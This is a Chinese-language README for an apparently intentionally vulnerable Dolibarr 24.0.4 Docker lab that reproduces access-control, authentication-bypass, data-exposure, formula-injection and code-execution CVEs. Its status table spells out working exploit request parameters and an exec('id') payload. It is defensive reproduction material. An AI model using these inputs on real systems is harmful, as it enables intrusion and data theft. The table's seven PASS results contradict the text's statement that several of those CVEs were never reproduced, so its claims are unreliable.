# Dolibarr 24.0.4 漏洞复现交付（CVE-2026-158236）

本目录是 **Dolibarr ERP/CRM 24.0.4**（上游 git tag `24.0.4`）可一键启动的 Docker 复现环境 + 证据链。
每条结论写在 `REPORT-<ID>.md`，本文件只做导航、镜像说明与重跑步骤。

- **CVE-2026-158236**（种子，CVSS 7.1 HIGH / CWE-862 缺失授权）：`htdocs/core/actions_massactions.inc.php`
  的逐对象访问检查只在 `$massaction` 非空时执行（24.0.4 第 144–152 行），但列表页确认对话框是以
  `action=<action>&confirm=yes` 提交的；受限用户可以直接向 `/societe/list.php` 发
  `action=assignsalerepresentative&confirm=yes&toselect[]=<任意第三方id>&commercial[]=<自己>`，
  向 `/projet/list.php` 发 `action=affectuser&confirm=yes&toselect[]=<任意私有项目id>&usertoaffect=<自己>&projectrole=..&tasksrole=..`，
  跳过检查把自己写进第三方的销售代表 / 私有项目及任务的联系人，从而持久读取其卡片、文档与任务
  → 本镜像上 **PASS**（真实页面请求 + 抓包 + DB 侧证据 + 24.0.5 修复版对照）。

## 目录

| 路径 | 说明 |
|---|---|
| `dolibarr-24.0.4.tar` | 镜像 tar（1,241,133,056 字节，`docker load -i` 导入，镜像名 `dolibarr:24.0.4`） |
| `MANIFEST.json` | 交付契约（镜像 digest、tar sha256/字节数、CVE 结论、nonce、pcap） |
| `REPORT-CVE-2026-158236.md` | 种子报告（PASS） |
| `poc/cve-2026-158236.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: <PASS\|FAIL\|UNVERIFIED> ...`） |
| `evidence/CVE-2026-158236.pcap` | 真实抓包（317 帧，含本次 nonce） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-158236-nvd-candidates.md` | NVD / CVE.org 关键词扩展候选（5 条 selected，未逐条复现，见下） |

复现状态：

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158236 | PASS | 317 | evidence/CVE-2026-158236.pcap | poc/cve-2026-158236.py | REPORT-CVE-2026-158236.md | restricted user restricted (id 2) posted action=assignsalerepresentative&confirm=yes toselect[]=1&commercial[]=2 and action=affectuser&confirm=yes toselect[]=1&usertoaffect=2 to /societe/list.php and /projet/list.php; before: all 8 target pages denied ("Access denied."); after: third party card shows 'Globex Private Thirdparty B', document download returns GLOBEX-B-PRIVATE-DOC-MARKER-9f2a6c1d, project card shows 'Apollo Secret Private Project', tasks page shows 'Apollo Secret Task', project document returns APOLLO-PROJECT-PRIVATE-DOC-MARKER-4b7e03d5 |
| CVE-2026-163740 | PASS | 163 | evidence/CVE-2026-163740.pcap | poc/cve-2026-163740.py | REPORT-CVE-2026-163740.md | unauthenticated POST /index.php with username=admin and empty password (authmode ldap,openid_connect) returned a logged-in session: /user/card.php?id=1 shows SuperAdmin card and admin-only /admin/index.php shows Setup page; WebDAV PROPFIND with Basic admin: (empty password) returned 207 Multi-Status and GET /dav/fileserver.php/private/apollo-admin-doc.txt returned W004-DAV-ADMIN-PRIVATE-MARKER-7d3e91a4; controls: wrong non-empty password refused on web login and DAV (401), DAV without credentials 401 |
| CVE-2026-163722 | PASS | 80 | evidence/CVE-2026-163722.pcap | poc/cve-2026-163722.py | REPORT-CVE-2026-163722.md | authenticated API user apiuser (user.user.lire, no HRM personal-information right) with DOLAPIKEY retrieved HR personal fields of other users via GET /api/index.php/users/<id>: user 3 (owner) birth=1985-04-12 personal_email=owner.personal@example.test personal_mobile=+33612345678 iplastlogin=203.0.113.77, user 1 (admin) birth=1979-11-03 personal_email=admin.personal@example.test personal_mobile=+33698765432; sqlfilters oracle returned 1 row for national_registration_number=NRN-OWNER-77004 and iplastlogin=203.0.113.77 (0 rows for a non-matching value); controls: no key 401, key without user.user.lire 403 |
| CVE-2026-156849 | PASS | 105 | evidence/CVE-2026-156849.pcap | poc/cve-2026-156849.py | REPORT-CVE-2026-156849.md | authenticated API user projectuser (projet:lire + societe:client:voir, NOT a contact of private project 1 public=0) with DOLAPIKEY listed tasks via GET /api/index.php/tasks: 1 row id 1 ref APOLLO-TSK-001 label 'Apollo Secret Task' description 'Private task in the private project (owned by user owner).'; controls: no key 401, restricted key (projet:lire, no societe:client:voir) got [], GET /tasks/1 -> 403, web UI /projet/card.php?id=1 and /projet/tasks.php?id=1 -> 'Access denied.' |
| CVE-2026-163623 | PASS | 360 | evidence/CVE-2026-163623.pcap | poc/cve-2026-163623.py | REPORT-CVE-2026-163623.md | note editor owner (no export right) planted formulas through the REST API (PUT /thirdparties/1 and PUT /contacts/1); admin then exported ExportDataset_company_2 (societe_2) as excel2007 and the XLSX sheet has live formula cells for c.note_private=<f>1+1</f>, c.note_public=<f>CONCATENATE("W004-CONTACT-FORMULA",1+1)</f>, s.note_private=<f>1+1</f>, s.note_public=<f>CONCATENATE("W004-THIRDPARTY-FORMULA",1+1)</f>; control: Text-typed firstname '=1+1' is escaped to string "'=1+1" (not a formula) and owner has no export right (Access denied) |
| CVE-2026-162901 | PASS | 196 | evidence/CVE-2026-162901.pcap | poc/cve-2026-162901.py | REPORT-CVE-2026-162901.md | unauthenticated callback state=forlogin-openid-<r> (scope openid only, no email) -> id_token without email claim -> User::fetch(0,'','',0,-1,null,0,1) returns the single user admin -> redirect username=admin&actionlogin=login&afteroauthloginreturn=google -> session authenticated as SuperAdmin (user/card.php?id=1 'SuperAdmin - Card', /admin/index.php 'Setup'); controls refused: state mismatch, unstored state, unknown email claim ('was not found'), state without forlogin- prefix |
| CVE-2026-155827 | PASS | 276 | evidence/CVE-2026-155827.pcap | poc/cve-2026-155827.py | REPORT-CVE-2026-155827.md | admin sets computed extrafield w004rce to ['new User' => 'exec']['new User']('id'); GET /societe/card.php?id=1 evaluates it through dol_eval_standard() (whitelist regex captures only "'new User']" -> sees 'new User' class User -> allowed) and exec('id') runs as www-data; card shows 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'; control: direct exec('id') is rejected ('Bad string syntax to evaluate ... white-listed functions') and produces no output |

总计 7 条：PASS=7 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像

- 导入与校验（校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，**没有**伴生 `.tar.sha256`）：
  ```bash
  sha256sum *.tar        # 应为 183736fc405f2c37fca4dc176854efd2dba47c57e19ca2849c344f181678f137
  stat -c%s *.tar        # 应为 1241133056
  docker load -i *.tar
  docker images          # 看到 dolibarr:24.0.4
  ```
  镜像 digest：`sha256:640e59f3c2a032a19be36648c97de82dfad8ce256e15617ff5f7e7cc9f232912`
  （`docker image inspect dolibarr:24.0.4 --format '{{.Id}}'`）。
- 内容：Debian bookworm + Apache 2.4 + PHP 8.2（mysqli/gd/mbstring/curl/xml/zip/intl/bcmath）
  + MariaDB（同容器，数据预置在镜像里），**上游 Dolibarr 24.0.4 `htdocs/` 原样**放到 `/var/www/html`，
  文档根 `/var/www/documents`。`entrypoint` 后台起 `mariadbd`、前台跑 apache。
  应用代码未改（`actions_massactions.inc.php` 是 24.0.4 原版），只做了「官方安装器等价」的安装与 lab 数据预置：
  导入 `htdocs/install/mysql/{tables,functions,data}`、`activateModule()` 激活
  `modUser`/`modSociete`/`modProjet`（外加默认自动启用的 agenda/fckeditor/export/import）、
  `MAIN_SECURITY_HASH_ALGO=password_hash`、写 `documents/install.lock`。
- 构建材料（Dockerfile、seed.php、entrypoint、原始 tar.gz）在归档目录
  `../dolibarr_24.0.4_work/docker/`（交付目录里不放构建物）。

## 默认凭据（镜像内置的 lab 数据）

| 用户 | 登录 | 口令 | 说明 |
|---|---|---|---|
| 超级管理员 | `admin` | `AdminPass2026!` | id 1，entity 0 |
| 受限用户 A | `restricted` | `Restricted2026!` | id 2：`societe:lire`+`societe:creer`+`projet:lire`+`projet:creer`，**无** `societe:client:voir` / `projet:all:lire` |
| 数据属主 B | `owner` | `OwnerPass2026!` | id 3：全部第三方/项目权限，第三方 B / 私有项目的属主 |

- 数据库：`dolibarr` / 用户 `dolibarr` / 口令 `dolibarrpass`（MySQL socket `localhost`；root 走 unix_socket，无口令）。
- lab 对象：
  - 第三方 B：`Globex Private Thirdparty B`（id 1，销售代表只有 owner），文档
    `documents/societe/1/globex-b-secret-doc.txt`（内容含 `GLOBEX-B-PRIVATE-DOC-MARKER-9f2a6c1d`）。
  - 私有项目：`Apollo Secret Private Project`（id 1，ref `APOLLO-PRJ-001`，`public=0`），联系人只有 owner；
    文档 `documents/projet/APOLLO-PRJ-001/apollo-secret-spec.txt`（含 `APOLLO-PROJECT-PRIVATE-DOC-MARKER-4b7e03d5`）。
  - 任务：`Apollo Secret Task`（id 1，ref `APOLLO-TSK-001`），执行人只有 owner。
  - 联系人角色（`llx_c_type_contact`）：project/internal `PROJECTCONTRIBUTOR`=54、`PROJECTLEADER`=53；
    project_task/internal `TASKCONTRIBUTOR`=58、`TASKEXECUTIVE`=57。
  - 完整 id 表在镜像内 `/opt/dolibarr-seed/lab-info.json`（非 web 可达，仅本地 `docker exec` 查看）。

## 启动（一键）

```bash
# 只绑 127.0.0.1，端口 18040 可自选
docker run -d --name doli-lab -p 127.0.0.1:18040:80 dolibarr:24.0.4
docker port doli-lab                          # 注意：若用 -P，每次都会重新分配宿主机端口
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18040/index.php   # 200 = 登录页
```

- 浏览器打开 `http://127.0.0.1:18040/`，用 `restricted` / `Restricted2026!` 登录，
  列表页 `http://127.0.0.1:18040/societe/list.php` 里看不到 `Globex Private Thirdparty B`（对照）。
- **每次 PoC 跑完都会改库**（把 restricted 加进第三方 B / 项目 1 的联系人）。要重跑 PoC 或重新演示，
  先 `docker rm -f doli-lab` 再 `docker run` 起一个干净容器（镜像里是干净状态，不落盘到宿主）。

## 一键验证

```bash
# 在交付目录（含 MANIFEST.json）里执行；需要 kit 的 repro-verify.sh（抓包 + nonce + 回写 MANIFEST）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-158236.py \
    --target http://127.0.0.1:18040 --cve CVE-2026-158236 \
    --capture-port 18040 --update-manifest
# 末行应为 REPRO_VERIFY: PASS（全部检查 PASS：登录 → 列表对照 → 8 项对照拒绝 → 2 个触发被接受（无权限错误提示）→ 8 项重放均读到数据）
```

只跑 PoC（不抓包）：`python3 poc/cve-2026-158236.py --target http://127.0.0.1:18040`，
末行 `REPRO_VERDICT: PASS ...`。

**修复版对照**（可选，需要另建 24.0.5 对照镜像，见 REPORT §3/§4）。
`python3 poc/cve-2026-158236.py --target http://127.0.0.1:18045 --mode fixed-control`
→ 末行 `REPRO_VERDICT: PASS`（24.0.5 上两次触发都被拒、8 个 URL 仍 `Access denied.`）。

## 已知现象（不是镜像坏了）

- 登录后首页显示 `Warning: setup not complete` 之类提示是正常的（本 lab 没有做完整公司资料/发票设置）；
  `MAIN_INFO_SOCIETE_NOM` 是占位名 `Dolibarr Lab Company`。
- Dolibarr 的 `accessforbidden()` 返回 **HTTP 200** + 正文 `<div class="error">Access denied. ... Current login: restricted`，
  **不是 403**；判断是否被拒请看正文（PoC 就是这么断言的）。
- 第一次启动要等 MariaDB 起来（entrypoint 轮询，通常 2–5 秒）；`HEALTHCHECK` 已配置。
- 镜像较大（约 1.2GB），因为同一容器里装了 MariaDB + Apache/PHP + 完整 Dolibarr 源码。
- 容器里的 MariaDB 数据卷 `/var/lib/mysql` 是**镜像内**的：`docker rm` 重建容器会回到干净初始状态
  （本 lab 就是这样设计的）。不要给 `/var/lib/mysql` 挂空卷，否则会没有表。
- 端口用 `-p` 手动映射时端口固定；`-P` 每次重新分配，用 `docker port doli-lab` 现查。

## 已知边界 / 这个环境不展示什么

- **只**验证了 CVE-2026-158236 的两个 action（`assignsalerepresentative`、`affectuser`）；
  其它同类 massaction（`setsupervisor`、`unassigncommercial` 等）没测。
- **扩展复现**（NVD+CVE.org，关键词 `dolibarr`，`api+cveorg`，hit 208 / selected 5）本次**没有逐条复现**；
  5 条候选（CVE-2026-155827 / CVE-2026-156849 / CVE-2026-156326 / CVE-2026-156009 / CVE-2026-156008）
  只在 `docs/CVE-2026-158236-nvd-candidates.md` 里登记，未建 PoC/报告，也未登记 MANIFEST。
  （种子 NVD CPE product `dolibarr-erp/crm` 直接做关键词会 EMPTY，所以显式用了 `--keyword dolibarr`。）
- 单实体、英文、无 multicompany；只测了 `restricted` 这一种受限权限组合（`societe:lire/creer` + `projet:lire/creer`，
  无 `societe:client:voir`/`projet:all:lire`）。
- 24.0.5 修复版对照用另建的 `dolibarr-control:24.0.5`（digest `sha256:d827e43e68e3e3bb8e45eaafa6998f421e284c673321df4317c0a9aadf27080e`），
  不在本交付目录/ tar 里（tar 只含 `dolibarr:24.0.4`）；对照结果与复跑命令见 REPORT §4/§6。
- 不覆盖其它 Dolibarr 页面/接口；不声称 24.0.5 已修复所有 `actions_massactions.inc.php` 同类问题。

## 安全声明

- 默认口令弱（见上），**只用于隔离实验环境**；严禁暴露公网或不可信网络（`docker run -P` 会发布到宿主所有接口，
  请像上面那样只绑 `127.0.0.1:<port>`）。镜像里 `install.lock` 已写、`conf.php` 只读。
- 容器内是完整 Dolibarr 管理界面（admin 超级管理员）+ 一个真实受限用户，属于**故意含漏洞**的靶场镜像。

## 证据与门禁

- 每条漏洞的证据、nonce、pcap 以 `MANIFEST.json` 与 `evidence/SHA256SUMS` 为准；
  `evidence/SHA256SUMS` 只登记 `evidence/` 下的 pcap；`evidence/MAP.tsv` 记录抓包溯源
  （iface/filter/帧数/sha256/抓包会话 nonce；本次运行 nonce 见 `MANIFEST.json` 的 `nonce` 字段）。
- 交付前门禁：`clean-delivery.sh` / `delivery-check.sh` 应输出 `DELIVERY_CHECK: PASS` / `CLEAN_DELIVERY: PASS`。
